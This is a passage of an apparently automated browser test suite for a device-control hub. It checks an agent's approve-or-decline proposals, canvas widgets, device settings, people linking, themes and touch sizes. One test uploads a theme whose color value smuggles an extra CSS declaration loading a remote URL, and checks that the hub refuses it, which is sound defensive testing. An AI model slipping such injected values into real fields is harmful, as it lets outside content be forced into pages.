        beside = owner.frame_locator("#besideFrame")
        await beside.locator(".theirs", has_text="Nothing looks wrong.").wait_for(timeout=8000)
        check("gone to another screen, it is still open and the conversation is still there", await owner.locator("#beside").is_visible() and "Is anything not working?" in await beside.locator(".mine").last.inner_text())
        await owner.set_viewport_size({"width": 1200, "height": 800})
        box_s = await owner.locator("#screen").bounding_box(); box_b = await owner.locator("#beside").bounding_box()
        check("with room, it is to the right of the screen", abs(box_b["width"] - 400) < 2 and abs(box_s["x"] + box_s["width"] - box_b["x"]) < 2 and abs(box_s["height"] - box_b["height"]) < 2, f"{box_s} {box_b}")
        if shots: await owner.screenshot(path=f"{shots}/19-ask-beside-wide.png")
        await owner.click("#besideClose")
        check("Close puts it away, hands the keyboard back to its word in the bar, and nothing is left running in it", await owner.locator("#beside").is_hidden() and await owner.evaluate("document.activeElement.textContent") == "Ask" and await owner.evaluate("document.getElementById('besideFrame').src") == "about:blank")
        await owner.reload()
        await owner.locator("#besides a", has_text="Ask").wait_for()
        check("closed, it stays closed", await owner.locator("#beside").is_hidden())
        await owner.goto(base + "/admin/people"); await owner.locator("#besides a", has_text="Ask").click()
        await owner.frame_locator("#besideFrame").locator("#q").wait_for()
        check("Ask opens beside the admin pages too, from the same word in the bar", await owner.locator("#beside").is_visible())
        await owner.locator("#besideClose").click()
        await owner.goto(base + "/s/one-fader"); await owner.locator("#besides a", has_text="Ask").wait_for()
        await owner.set_viewport_size({"width": 390, "height": 844})
        sam_bar = await (await sam_ctx.new_page()).goto(base + "/s/one-fader")
        sam_page = sam_ctx.pages[-1]
        await sam_page.locator("#barWho", has_text="S").wait_for()
        check("someone who was not given Ask has no such word in their bar", await sam_page.locator("#besides a").count() == 0)
        await sam_page.close()

        # --- The agent draws a canvas: it is on Canvas to look at before the yes, and kept only after it ---
        made = await owner.evaluate("""async () => (await (await fetch('/admin/api/role', {method: 'POST', headers: {'content-type': 'application/json'}, body: JSON.stringify({role: {name: 'Draws canvases', grants: {canvas: ['see', 'use', 'arrange']}}})})).json()).ok""")
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        await robin.get_by_role("button", name="Roles").click()
        await owner.locator("#dlgBody label.check", has_text="Draws canvases").locator("input").check()
        await ok_dialog()
        await owner.set_viewport_size({"width": 1200, "height": 800})
        await owner.goto(base + "/s/canvas")
        await owner.locator("#besides a", has_text="Ask").click()
        beside = owner.frame_locator("#besideFrame"); canvas_f = owner.frame_locator("#screen")
        await beside.locator("#name", has_text="Ask Robin").wait_for(timeout=8000)
        await beside.locator("#q").fill("Make a canvas with input 1 on it"); await beside.locator("#q").press("Enter")
        await beside.locator(".yesno").wait_for(timeout=15000)
        await canvas_f.locator("#proposedNote").wait_for(timeout=8000)
        card = await beside.locator(".yesno").inner_text()
        check("asked to make a canvas, the hub asks yes or no, and Canvas beside it shows what was drawn, marked as not saved", made and "Save new “drawn-by-robin” to Canvas?" in card and "Preview, not saved" in await canvas_f.locator("#proposedNote").inner_text() and "Drawn by Robin" in await canvas_f.locator("#board").inner_text() and await canvas_f.locator("#name").inner_text() == "Drawn by Robin", card)
        check("what is shown before the yes cannot be pressed, and cannot be arranged", await canvas_f.locator("#board").get_attribute("inert") is not None and await canvas_f.locator("#arrange").is_hidden())
        if shots: await owner.screenshot(path=f"{shots}/20-canvas-proposed.png")
        await beside.locator(".yesno button", has_text="Approve").click()
        await beside.locator(".theirs", has_text="it was kept").wait_for(timeout=15000)
        await canvas_f.locator("#proposedNote").wait_for(state="hidden")
        await canvas_f.locator("#arrange").wait_for()
        check("after the yes it is a canvas like any other: shown, live, and theirs to arrange", (await canvas_f.locator("#switcher").is_visible() or await canvas_f.locator("#name").is_visible()) and await beside.locator(".waiting.done").inner_text() == "Approved" and "Drawn by Robin" in await canvas_f.locator("#board").inner_text() and await canvas_f.locator("#board").get_attribute("inert") is None and "Saved “drawn-by-robin” in Canvas" in await beside.locator("#talk").inner_text())
        if shots: await owner.screenshot(path=f"{shots}/21-canvas-kept.png")
        # A change to how something looks is shown as well as said: the picture and the color, now and after.
        await beside.locator("#q").fill("Label input 3 with a red microphone"); await beside.locator("#q").press("Enter")
        await beside.locator(".yesno .look").first.wait_for(timeout=15000)
        seen = await beside.locator(".yesno").evaluate("""e => [...e.querySelectorAll('.look')].map(r => [...r.querySelectorAll(':scope > span')].map(s => { const i = s.querySelector('i'), c = i && getComputedStyle(i);
          return [s.firstChild.textContent, s.querySelector('b').textContent, i ? i.className : '', i ? (i.className === 'color' ? c.backgroundColor : (c.webkitMaskImage || c.maskImage).slice(0, 31)) : '']; }))""")
        check("asked to change a label's picture and color, the card shows each as it is now and as it would be, in the driver's picture and color",
              seen == [[["Now", "None", "", ""], ["Change to", "Microphone", "picture", 'url("data:image/svg+xml;base64,']], [["Now", "Gray", "color", "rgb(138, 143, 152)"], ["Change to", "Red", "color", "rgb(229, 72, 77)"]]], str(seen))
        if shots: await owner.screenshot(path=f"{shots}/17b-ask-look.png")
        await beside.locator(".yesno button.no").click()
        await beside.locator(".theirs", has_text="Declined by the user").last.wait_for(timeout=15000)
        await beside.locator("#send", has_text="Ask").wait_for()
        await owner.click("#besideClose")
        await owner.set_viewport_size({"width": 390, "height": 844})

        # A countdown tied to a value counts to the time that value holds, and shows a dash while it holds none.
        await admin("/admin/api/screen/connections", {"id": "canvas", "drivers": ["sim-console", "sim-switch", lamp_id, "sim-plan"], "confirm": OWNER_PIN})
        with open(os.path.join(canvas_dir, "times.json"), "w") as f:
            json.dump({"kind": "canvas", "name": "Times", "pages": [{"name": "One", "pieces": [
                {"type": "countdown", "at": [1, 1, 4, 2], "title": "Next", "until": {"key": "plan/time/next/starts", "device": "sim-plan"}},
                {"type": "countdown", "at": [1, 3, 4, 2], "title": "Ends", "until": {"key": "plan/time/now/ends", "device": "sim-plan"}},
                {"type": "readout", "at": [1, 5, 4, 1], "title": "Starts", "key": "plan/next/starts", "device": "sim-plan"},
                {"type": "readout", "at": [1, 6, 4, 1], "title": "Occasion", "key": "plan/next/title", "device": "sim-plan"},
                {"type": "list", "at": [1, 7, 4, 4], "title": "Order", "key": "plan/items", "device": "sim-plan", "show": ["title", "key", "length"],
                 "mark": {"field": "number", "key": "plan/now/item/number", "device": "sim-plan"}},
                {"type": "button", "at": [1, 11, 2, 1], "title": "Next", "key": "plan/now/advance", "device": "sim-plan"}]}]}, f)
        await owner.goto(base + "/s/canvas")
        check("a screen's page does not stretch when pulled either", await owner.evaluate("() => getComputedStyle(document.documentElement).overscrollBehaviorY") == "none")
        tv = owner.frame_locator("#screen")
        await tv.locator('#switchList [data-id="times"]').wait_for(state="attached", timeout=10000)
        # A screen is shut in its own box, and still wears the hub's colors: it loads the one file they are in.
        check("a screen has the same colors as the hub around it", await tv.locator("html").evaluate(accent) == hub_accent and await tv.locator("body").evaluate("e => getComputedStyle(e).color") == "rgb(244, 244, 245)")
        await choose(tv, "times"); await tv.locator("#board .countdown .num").first.wait_for()
        counting = re.compile(r"^\+?\d+:\d\d(:\d\d)?$")
        shown = ""
        for _ in range(60):
            shown = await tv.locator("#board .countdown .num").first.inner_text()
            if counting.match(shown): break
            await owner.wait_for_timeout(100)
        again = shown
        for _ in range(30):
            again = await tv.locator("#board .countdown .num").first.inner_text()
            if again != shown: break
            await owner.wait_for_timeout(100)
        check("a countdown tied to a value counts down to the time the device holds", bool(counting.match(shown)) and not shown.startswith("+") and again != shown and bool(counting.match(again)), f"{shown} {again}")
        # The simulated plan is between times unless this happens to run during one, so the second has nothing to count to.
        ends = await tv.locator("#board .countdown .num").nth(1).inner_text()
        check("while the device holds no time it shows a dash, and counts when it holds one", ends == "—" or bool(counting.match(ends)), ends)
        # A value its definition says holds a time is shown as a time where the person is, not as the text the device sent.
        starts = tv.locator("#board .readout .num").first
        said, whole = await starts.inner_text(), await starts.get_attribute("title") or ""
        check("a value that holds a time is shown as a time, with the whole date on hover", bool(re.match(r"^(\w{3} |\w{3} \d{1,2}, (\d{4}, )?)\d{1,2}:\d\d", said)) and "T" not in said and str(datetime.date.today().year)[:3] in whole, f"{said} | {whole}")
        check("other text is left as it is", (await tv.locator("#board .readout .num").nth(1).inner_text()) != "" and (await tv.locator("#board .readout .num").nth(1).get_attribute("title") or "") == "")
        if shots: await owner.screenshot(path=f"{shots}/22-countdown-to-a-value.png")

        # A list piece shows a list a device holds, a row to a line, with the fields the canvas asked for.
        lines = tv.locator("#board .list .line")
        await lines.first.wait_for(timeout=10000)
        first = await lines.first.locator("span").all_inner_texts()
        fourth = await lines.nth(3).locator("span").all_inner_texts()
        check("a list piece shows a list a device holds, a row to a line", await lines.count() == 9 and first == ["Doors open", "", "10:00"] and fourth == ["First song", "G", "4:30"], f"{first} {fourth}")
        check("no row is marked while nothing is on", await tv.locator("#board .list .line.on").count() == 0)
        # The row to mark is the one whose field equals a value held beside the list. Moving the place moves the mark.
        mode = await admin("/admin/api/driver/mode", {"id": "sim-plan", "mode": "act", "confirm": OWNER_PIN})
        step = tv.locator("#board button.piece", has_text="Next")
        for want in ["Doors open", "Welcome"]:
            for _ in range(40):
                if await step.is_enabled() and "off" not in (await step.get_attribute("class") or ""): break
                await owner.wait_for_timeout(100)
            await step.click()
            try: await tv.locator("#board .list .line.on .main", has_text=want).wait_for(timeout=5000)
            except Exception: pass
        on = await tv.locator("#board .list .line.on .main").all_inner_texts()
        check("the row whose number is the item on now is marked, and the mark moves with it", on == ["Welcome"], f"{on} {mode}")
        if shots: await owner.screenshot(path=f"{shots}/24-canvas-list.png")
        # Arranging: a list piece says which columns it shows and which row it marks, and a new one is tied to a list.
        await tv.locator("#arrange").click(); await tv.locator("#board .cell").first.wait_for()
        await tv.locator("#board .slot", has=tv.locator(".list")).first.click(); await tv.locator("#panel h2", has_text="List").wait_for()
        hints = " ".join(await tv.locator("#panel .hint").all_inner_texts())
        check("a chosen list says its columns and the row it marks, and names the fields its device gives it", await tv.locator("#setShow").input_value() == "title, key, length" and await tv.locator("#setMark").input_value() == "number = plan/now/item/number" and "This list has: number, title, kind, length, part, key" in hints, hints[:200])
        await tv.locator("#addPiece").select_option("list"); await tv.locator("#pickFind").wait_for()
        offered = await tv.locator("#pickList .pick").all_inner_texts()
        check("a new list is offered a device's lists and nothing else", len(offered) == 2 and "plan/items" in offered[0] + offered[1] and "plan/people" in offered[0] + offered[1], str(offered))
        await tv.locator("#pickList .pick", has_text="plan/people").click(); await tv.locator("#panel h2", has_text="List").wait_for()
        await tv.locator("#setShow").fill("name, position"); await tv.locator("#setShow").press("Tab")
        await tv.locator("#board .slot.sel .list .line").first.wait_for()
        who_on = await tv.locator("#board .slot.sel .list .line").first.locator("span").all_inner_texts()
        check("the new list shows the columns it was given, in that order", await tv.locator("#setKey").input_value() == "plan/people" and who_on == ["Ada Okafor", "Vocals"], str(who_on))
        if shots: await owner.screenshot(path=f"{shots}/25-canvas-list-arranging.png")
        # Cancel asks before losing changes, so it is pressed twice. Nothing of this is kept.
        await tv.locator("#cancel").click(); await tv.locator("#cancel").click()
        await tv.locator("#arrange").wait_for()

        # A list is a kind of value, so a screen that draws whatever a device has draws it too: a line for each row.
        await admin("/admin/api/screen/connections", {"id": "controls", "drivers": ["sim-plan"], "confirm": OWNER_PIN})
        await owner.goto(base + "/s/controls")
        lf = owner.frame_locator("#screen")
        await lf.locator(".lines div").first.wait_for(timeout=10000)
        lines = await lf.locator(".row.listed").first.locator(".lines div").all_inner_texts()
        check("a screen that draws what a device has shows a list as a line for each row", len(lines) == 9 and lines[0].startswith("1 · Doors open") and "[object" not in " ".join(lines), str(lines[:2]))
        people = await lf.locator(".row.listed").nth(1).locator(".lines div").all_inner_texts()
        check("and the second list beside it, without what the device knows each person by", len(people) == 6 and "Drums" in " ".join(people) and people[0] == "Ada Okafor · Band · Vocals · confirmed", str(people[:2]))
        if shots: await owner.screenshot(path=f"{shots}/23-controls-lists.png", full_page=True)

        # What a driver says about its own settings is shown beside them: a name a person would use, what the
        # setting does, and a list to pick from where the driver says the text is one of a few words.
        await admin("/admin/api/screen/connections", {"id": "controls", "drivers": ["sim-console"], "confirm": OWNER_PIN})
        await owner.goto(base + "/s/controls")
        nf = owner.frame_locator("#screen")
        await nf.locator("#find").fill("input/3/own/eq")
        model = nf.locator(".row", has_text="console/input/3/own/eq/model")
        await model.wait_for(timeout=10000)
        check("a setting the board spells its own way is called what its driver calls it", await model.locator(".name b").inner_text() == "EQ model", await model.locator(".name b").inner_text())
        check("with what the driver says it does, under its name", "Which EQ the strip uses" in await model.locator(".name small").inner_text())
        picks = await model.locator("select option").all_inner_texts()
        check("where the driver says it is one of a few words, they are picked from a list by what each is called", picks == ["Standard", "Vintage"], str(picks))
        await model.locator("select").select_option("VINTAGE"); await owner.wait_for_timeout(700)
        check("picking one sets it on the device", (await state("sim-console"))["console/input/3/own/eq/model"] == "VINTAGE")
        gain = nf.locator(".row", has_text="console/input/3/own/eq/low-gain")
        check("a setting with a range says the range and its unit where it is typed", await gain.locator("input").get_attribute("placeholder") == "-15 to 15" and "dB" in await gain.locator(".ctl").inner_text(), await gain.locator(".ctl").inner_text())
        await nf.locator("#find").fill("eq model")
        await nf.locator(".row .name b", has_text="EQ model").first.wait_for(timeout=5000)
        check("and it is found by the driver's name for it", await nf.locator(".row .name b", has_text="EQ model").count() > 1)
        # What a word looks like, where the driver says: a color as a patch of it, and a picture the driver
        # ships, handed over by the hub and shown as an image in the color of the words around it.
        await nf.locator("#find").fill("input/3/")
        tint = nf.locator(".row", has_text="console/input/3/color")
        await tint.wait_for(timeout=5000)
        await tint.locator("select").select_option("2"); await owner.wait_for_timeout(700)
        patch = tint.locator(".look")
        check("a label's color is shown as that color, beside its name", await patch.is_visible() and await patch.evaluate("e => getComputedStyle(e).backgroundColor") == "rgb(229, 72, 77)" and await patch.get_attribute("title") == "Red", str(await patch.evaluate("e => getComputedStyle(e).backgroundColor")))
        badge = nf.locator(".row", has_text="console/input/3/icon")
        check("an icon that is no picture shows none", await badge.locator(".look").is_hidden())
        await badge.locator("select").select_option("1"); await owner.wait_for_timeout(700)
        shown = await badge.locator(".look").evaluate("e => [e.className, getComputedStyle(e).webkitMaskImage || getComputedStyle(e).maskImage, e.title]")
        check("a label's icon is shown as the picture its driver ships for it", await badge.locator(".look").is_visible() and shown[0] == "look picture" and shown[1].startswith('url("data:image/svg+xml;base64,') and shown[2] == "Microphone", str(shown)[:120])
        check("and both were set on the device", [(await state("sim-console"))[f"console/input/3/{k}"] for k in ("color", "icon")] == ["2", "1"])
        await nf.locator("#find").fill("input/3/mute")
        plain = nf.locator(".row", has_text="console/input/3/mute")
        await plain.wait_for(timeout=5000)
        check("a value the driver says nothing of is shown as before", await plain.locator(".name small").count() == 0 and await plain.locator(".name b").inner_text() == "Mute")
        # A name is set where the board says its names can be, and the board keeps as much of it as it keeps.
        await nf.locator("#find").fill("input/40/name")
        named = nf.locator(".row", has_text="console/input/40/name")
        await named.wait_for(timeout=5000)
        await named.locator("input").fill("Keys left hand side"); await named.get_by_role("button", name="Set").click(); await owner.wait_for_timeout(700)
        check("a name is typed and set on a board that says its names can be", (await state("sim-console"))["console/input/40/name"] == "Keys left hand s", (await state("sim-console"))["console/input/40/name"])
        check("with what the driver says of a name under it", "keeps the first 16 characters" in await named.locator(".name small").inner_text())
        await named.locator("input").fill("Input 40"); await named.get_by_role("button", name="Set").click(); await owner.wait_for_timeout(500)
        await nf.locator("#find").fill("input/40/source")
        fed = nf.locator(".row", has_text="console/input/40/source")
        await fed.wait_for(timeout=5000)
        check("what feeds an input is shown and cannot be typed over", await fed.locator("input").count() == 0 and "USB 8" in await fed.locator(".ctl").inner_text(), await fed.locator(".ctl").inner_text())
        if shots:
            was = owner.viewport_size
            await nf.locator("#find").fill("input/3/own")
            await owner.set_viewport_size({"width": 1280, "height": 800}); await owner.wait_for_timeout(300)
            await owner.screenshot(path=f"{shots}/23b-controls-notes.png", full_page=True)
            await owner.set_viewport_size({"width": 390, "height": 844}); await owner.wait_for_timeout(300)
            await owner.screenshot(path=f"{shots}/23c-controls-notes-phone.png", full_page=True)
            await owner.set_viewport_size(was)
        await admin("/admin/api/screen/connections", {"id": "controls", "drivers": ["sim-plan"], "confirm": OWNER_PIN})

        # People a device knows are offered under the people the hub has: each can be added, or linked to an account.
        await owner.set_viewport_size({"width": 1280, "height": 900})
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#foundList .item")
        offered = await owner.locator("#foundList .item h3").all_inner_texts()
        check("people a device knows who have no account are offered, once each, with where they are from", offered == ["Ada Okafor", "Ben Ruiz", "Chloe Tan", "Dev Patel", "Eli Stone"] and "Simulated plan" in await owner.locator("#foundList .item").first.inner_text(), str(offered))
        await owner.locator("#foundList .item", has_text="Ada Okafor").get_by_role("button", name="Add", exact=True).click()
        ada = owner.locator("#people .item", has_text="Ada Okafor")
        await ada.wait_for()
        check("Add makes the account and links it in one step", "Linked: Simulated plan" in await ada.inner_text() and "Invited" in await ada.inner_text() and await owner.locator("#foundList .item").count() == 4, await ada.inner_text())
        await owner.locator("#foundList .item", has_text="Ben Ruiz").get_by_role("button", name="Link to account").click()
        await owner.locator("#linkTo").wait_for()
        choices = await owner.locator("#linkTo option").all_inner_texts()
        await owner.locator("#linkTo").select_option(label="Sam"); await owner.locator("#dlgOk").click()
        sam_item = owner.locator("#people .item", has=owner.locator("h3", has_text=re.compile(r"^Sam")))
        await sam_item.locator(".chip", has_text="Linked: Simulated plan").wait_for()
        check("Link to account ties someone a device knows to an account the hub has, and offers no agent and nobody already linked there", "Sam" in choices and "Ada Okafor" not in choices and not any("Robin" in c for c in choices) and await owner.locator("#foundList .item").count() == 3, str(choices))
        if shots: await owner.screenshot(path=f"{shots}/26-people-from-devices.png", full_page=True)
        await more(sam_item); await sam_item.get_by_role("button", name="Unlink Simulated plan").click()
        await owner.wait_for_function("() => document.querySelectorAll('#foundList .item').length === 4")
        check("Unlink takes the link away and leaves the account", await sam_item.count() == 1 and "Linked" not in await sam_item.inner_text(), await sam_item.inner_text())
        # Someone who will never use the hub can be hidden, is listed as hidden, and can be shown again.
        await owner.get_by_role("button", name="Hide Eli Stone").click()
        await owner.wait_for_function("() => document.querySelectorAll('#foundList .item').length === 3")
        check("Hide stops someone being offered, and says how many are hidden", await owner.locator("#hiddenFoundCount").inner_text() == "Hidden (1)" and "Eli Stone" not in await owner.locator("#foundList").inner_text())
        check("the hidden are out of the way until asked for", not await owner.locator("#hiddenFoundList").is_visible())
        await owner.locator("#hiddenFoundCount").click()
        check("and are listed by name with where they are from", "Eli Stone" in await owner.locator("#hiddenFoundList").inner_text() and "Simulated plan" in await owner.locator("#hiddenFoundList").inner_text())
        if shots: await owner.locator("#found").screenshot(path=f"{shots}/26a-hidden-people.png")
        await owner.get_by_role("button", name="Show Eli Stone").click()
        await owner.wait_for_function("() => document.querySelectorAll('#foundList .item').length === 4")
        check("Show offers them again, and with nobody hidden the list of hidden is gone", "Eli Stone" in await owner.locator("#foundList").inner_text() and not await owner.locator("#hiddenFound").is_visible())

        sam_screens = [s["id"] for s in (await (await sam_ctx.request.get(base + "/auth/me")).json()).get("screens", [])]
        check("someone who was not given the ability has no Ask screen", "ask" not in sam_screens and len(sam_screens) > 0, str(sam_screens))

        # --- A device can be turned off: it stays in the list with what was decided for it, and its program is not run ---
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        knew = await owner.locator("#foundList .item").count()
        await owner.goto(base + "/admin/devices/sim-plan"); await owner.get_by_role("button", name="Turn off").wait_for()
        await owner.get_by_role("button", name="Turn off").click()
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.get_by_role("button", name="Turn on").wait_for()
        check("a device that was turned off says so, and offers to be turned on", "Turned off" in await owner.locator("#drivers").inner_text() and await owner.get_by_role("button", name="Turn off").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/26b-turned-off.png", full_page=True)
        await owner.goto(base + "/admin"); await owner.locator("#homeDetail", has_text="turned off").wait_for()
        check("Home counts it apart and does not ask anyone to look at it", "1 turned off" in await owner.locator("#homeDetail").inner_text() and "Simulated plan" not in await owner.locator("#needsList").inner_text())
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        await owner.wait_for_timeout(500)
        check("the people only that device knew are no longer offered", knew > 0 and await owner.locator("#foundList .item").count() == 0, str(knew))
        await owner.goto(base + "/admin/devices/sim-plan"); await owner.get_by_role("button", name="Turn on").click()
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.get_by_role("button", name="Turn off").wait_for()
        await owner.goto(base + "/admin/people")
        try:
            await owner.locator("#foundList .item").first.wait_for(timeout=10000); ok = await owner.locator("#foundList .item").count() == knew
        except Exception: ok = False
        check("turned on again, it is back as it was, and so are they", ok)

        # --- The typeface is a file of the hub's own, on its pages and inside a screen's sandbox ---
        drawn = "() => [...document.fonts].some((f) => f.family.replace(/[\"']/g, '') === 'Geist' && f.status === 'loaded')"
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        try:
            await owner.wait_for_function(drawn, timeout=10000); ok = True
        except Exception: ok = False
        check("a page of the hub is drawn in the typeface kept with the hub", ok)
        asked = []
        owner.on("request", lambda r: asked.append(r.url) if "font" in r.resource_type else None)
        await owner.goto(base + "/s/controls")
        await owner.frame_locator("#screen").locator(".lines div").first.wait_for(timeout=10000)
        inside = next(f for f in owner.frames if "/screens/controls/" in f.url)
        try:
            await inside.wait_for_function(drawn, timeout=10000); ok = True
        except Exception: ok = False
        check("and so is a screen in its sandbox, which has no origin of its own", ok)
        check("every typeface asked for is the hub's own file", all(u.startswith(base + "/_hub/fonts/") for u in asked), str(asked))

        # --- Appearance: a theme is other values for the hub's colors, chosen once for the hub and every screen ---
        ground = "(b) => getComputedStyle(b).backgroundColor"
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#themes .theme")
        offered = await owner.locator("#themes .theme-pick").all_inner_texts()
        check("Settings offers the hub's own theme first and the ones that ship with it", [t.strip() for t in offered] == ["Dark", "Light"] and await owner.locator("#themes input:checked").get_attribute("value") == "dark", str(offered))
        dark = await owner.locator("body").evaluate(ground)
        samples = await owner.evaluate("() => [...document.querySelectorAll('#themes .sample')].map((s) => getComputedStyle(s).backgroundColor)")
        check("each theme is shown as a sample in its own colors, whichever is in use", len(set(samples)) == 2 and samples[0] == dark, str(samples))
        if shots: await owner.locator("#secLook").screenshot(path=f"{shots}/27-appearance.png")
        await owner.locator("#themes .theme", has_text="Light").click()
        await owner.locator("#themeMsg", has_text="Saved.").wait_for()
        await owner.wait_for_function("(was) => getComputedStyle(document.body).backgroundColor !== was", arg=dark)
        light = await owner.locator("body").evaluate(ground)
        check("choosing one changes the page at once, with no reload", light == "rgb(236, 236, 239)" and light == samples[1], light)
        check("a QR code stays dark on light in a light theme, which is what a camera reads", await qr_shown(owner, "http://192.168.1.20:8080/join#K7QF-2MXD", "#secLook", f"{shots}/27d-qr-light.png" if shots else None))
        check("and the browser is told which way around it is, for its own scroll bars and controls", await owner.evaluate("() => getComputedStyle(document.documentElement).colorScheme") == "light")
        if shots:
            await owner.screenshot(path=f"{shots}/27b-settings-light.png", full_page=True)
            for name, where in [("home", "/admin"), ("devices", "/admin/devices"), ("people", "/admin/people"), ("automations", "/admin/automations"), ("screens", "/admin/screens")]:
                await owner.goto(base + where); await owner.wait_for_timeout(700)
                await owner.screenshot(path=f"{shots}/28-light-{name}.png", full_page=True)
        # A screen is in a sandbox and links one file of the hub's. That file now carries the chosen colors.
        await owner.goto(base + "/s/controls")
        lf = owner.frame_locator("#screen")
        await lf.locator(".lines div").first.wait_for(timeout=10000)
        check("a screen follows the theme with nothing of its own to change", await lf.locator("body").evaluate(ground) == light, await lf.locator("body").evaluate(ground))
        if shots: await owner.screenshot(path=f"{shots}/29-light-controls.png", full_page=True)
        await owner.goto(base + "/s/canvas")
        await owner.frame_locator("#screen").locator("#board").wait_for(timeout=10000)
        check("so does a screen that draws a board", await owner.frame_locator("#screen").locator("body").evaluate(ground) != dark)
        if shots:
            await owner.wait_for_timeout(700); await owner.screenshot(path=f"{shots}/29b-light-canvas.png")
        # Everyone's pages are the hub's: Sam's change on the next load, and so does the page for signing in.
        theirs = await sam_ctx.new_page()
        await theirs.goto(base + "/"); await theirs.wait_for_load_state("networkidle")
        check("someone else's page is in the chosen theme the next time it loads", await theirs.locator("body").evaluate(ground) == light)
        if shots: await theirs.screenshot(path=f"{shots}/29c-light-sam.png")
        await theirs.close()
        out_ctx = await b.new_context(**phone); out = await out_ctx.new_page()
        await out.goto(base + "/signin"); await out.wait_for_selector("#go")
        check("and the sign-in page, before anyone has said who they are", await out.locator("body").evaluate(ground) == light)
        if shots: await out.screenshot(path=f"{shots}/29d-light-signin.png")
        await out_ctx.close()
        r = await admin("/admin/api/theme", {"theme": "no-such-theme"})
        check("a theme the hub does not have cannot be chosen", r.get("ok") is False and "not found" in r.get("message", "").lower(), str(r))
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#themes .theme")
        check("the choice is remembered", await owner.locator("#themes input:checked").get_attribute("value") == "light")
        await owner.locator("#themes .theme", has_text="Dark").click()
        await owner.wait_for_function("(was) => getComputedStyle(document.body).backgroundColor === was", arg=dark)
        check("choosing Dark again puts the hub's own colors back", await owner.evaluate("() => getComputedStyle(document.documentElement).colorScheme") == "dark")
        # A theme from a file: checked by the hub, shown beside the others, and removable. Adding does not choose it.
        sea = {"id": "sea", "title": "Sea", "scheme": "dark", "colors": {"chassis": "#04141c", "panel": "#0b2530", "well": "#10303d", "rail": "#1d4656", "accent": "#38bdf8"}}
        as_file = lambda name, text: {"name": name, "mimeType": "application/json", "buffer": text.encode()}
        await owner.set_input_files("#themeFile", as_file("fog.json", json.dumps({**sea, "id": "fog", "colors": {"text": "#0b2530"}})))
        await owner.locator("#themeMsg.bad").wait_for()
        said = await owner.locator("#themeMsg").inner_text()
        check("a theme whose words could not be read is refused, with which words on what", "Theme not added" in said and "text on chassis" in said and await owner.locator("#themes .theme").count() == 2, said)
        await owner.set_input_files("#themeFile", as_file("sly.json", json.dumps({**sea, "colors": {"accent": "#fff; background: url(https://example.com/x.png)"}})))
        await owner.locator("#themeMsg.bad", has_text="Theme not added").wait_for()
        check("and one that tries to carry a style in a color", await owner.locator("#themes .theme").count() == 2)
        await owner.set_input_files("#themeFile", as_file("sea.json", json.dumps(sea)))
        await owner.locator("#themeMsg", has_text="Added Sea.").wait_for()
        await owner.locator("#themes .theme", has_text="Sea").wait_for()
        check("a theme added from a file is offered beside the others, and is not chosen by being added", [t.strip() for t in await owner.locator("#themes .theme-pick").all_inner_texts()] == ["Dark", "Light", "Sea"] and await owner.locator("#themes input:checked").get_attribute("value") == "dark")
        check("only one added here can be removed", await owner.locator("#themes .theme-choice button").all_inner_texts() == ["Remove"])
        await owner.locator("#themes .theme", has_text="Sea").click()
        await owner.wait_for_function("() => getComputedStyle(document.body).backgroundColor === 'rgb(4, 20, 28)'")
        check("choosing it shows the hub in its colors", True)
        if shots: await owner.screenshot(path=f"{shots}/27c-added-theme.png", full_page=True)
        await owner.get_by_role("button", name="Remove Sea").click()
        await owner.locator("#themeMsg", has_text="Removed.").wait_for()
        await owner.wait_for_function("(was) => getComputedStyle(document.body).backgroundColor === was", arg=dark)
        # The colors change as soon as the hub answers. The list is drawn again a moment after.
        await owner.wait_for_function("() => document.querySelectorAll('#themes .theme').length === 2 && document.querySelector('#themes input:checked')?.value === 'dark'")
        check("removing the one in use puts the hub back in its own colors", await owner.locator("#themes .theme").count() == 2 and await owner.locator("#themes input:checked").get_attribute("value") == "dark")

        # --- A control is tall enough for a finger on a touch screen, and keeps its compact size for a mouse ---
        tall = "(sel) => [...document.querySelectorAll(sel)].filter((e) => e.offsetParent).map((e) => Math.round(e.getBoundingClientRect().height))"
        await owner.set_viewport_size({"width": 390, "height": 844})
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item button.small")
        heights = await owner.evaluate(tall, "#people button.small, #barTabs a, #barExtras a, #barWho, #barHere")
        check("on a touch screen the small buttons and the bar's links are at least 44 px tall", len(heights) > 5 and min(heights) >= 44, str(sorted(set(heights))))
        if shots: await owner.screenshot(path=f"{shots}/30-touch-people.png", full_page=True)
        await owner.goto(base + "/s/canvas")
        tv = owner.frame_locator("#screen")
        await tv.locator("#board").wait_for(timeout=10000)
        heights = await tv.locator("body").evaluate("(b, sel) => [...b.querySelectorAll(sel)].filter((e) => e.offsetParent).map((e) => Math.round(e.getBoundingClientRect().height))", "header button, #layouts button, #pages button")
        check("and so are a screen's own", len(heights) > 0 and min(heights) >= 44, str(sorted(set(heights))))
        if shots: await owner.screenshot(path=f"{shots}/30b-touch-canvas.png")
        desk_ctx = await b.new_context(viewport={"width": 1280, "height": 900}); desk = await desk_ctx.new_page()
        await desk.goto(base + "/signin"); await desk.wait_for_selector("#go")
        await desk.fill("#name", "Evan"); await desk.fill("#secret", OWNER_PIN); await desk.click("#go")
        await desk.wait_for_url(lambda u: "/signin" not in u); await desk.goto(base + "/admin/people"); await desk.wait_for_selector("#people .item button.small")
        heights = await desk.evaluate(tall, "#people button.small")
        check("with a mouse they stay compact", len(heights) > 0 and max(heights) < 44, str(sorted(set(heights))))
        await desk_ctx.close()

        # --- The page holds still while nothing changes, so a tap is never lost to a button being built again ---
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item button.small")
        await owner.wait_for_timeout(500)
        await owner.evaluate("() => { window.kept = [...document.querySelectorAll('#people button, #roles button, #newRole, #barTabs a')]; }")
        await owner.wait_for_timeout(9000)  # the page asks the hub every 4 seconds
